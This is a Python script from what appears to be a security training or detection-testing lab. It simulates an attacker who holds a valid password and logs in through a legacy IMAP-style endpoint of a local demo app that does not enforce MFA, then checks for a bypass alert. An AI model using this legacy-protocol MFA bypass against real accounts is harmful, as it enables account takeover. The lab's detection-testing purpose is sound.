"""
Attack Simulation: Legacy Protocol Bypass
--------------------------------------------
Simulates an attacker who knows a valid password and uses a legacy
authentication endpoint (e.g. IMAP/POP3/SMTP-AUTH) that was never updated
to enforce MFA, completely skipping the MFA step used by the main login.

Run the target app first (python app/server.py), then run this:
    python attacks/legacy_bypass_attack.py
"""

import requests
from config import TARGET_URL, VICTIM_USER, VICTIM_PASSWORD

ATTACKER_IP = "192.0.2.150"


def run():
    print(f"[*] Attempting legacy IMAP-style login for '{VICTIM_USER}' "
          f"(this endpoint does not enforce MFA)...\n")

    r = requests.post(f"{TARGET_URL}/legacy/imap-login", json={
        "username": VICTIM_USER,
        "password": VICTIM_PASSWORD,
        "sim_ip": ATTACKER_IP,
        "device_id": "legacy-mail-client",
    })
    print(f"  -> {r.json()}")
    print("\n[+] Attack complete. Check the dashboard for a LEGACY_PROTOCOL_BYPASS alert.")


if __name__ == "__main__":
    run()
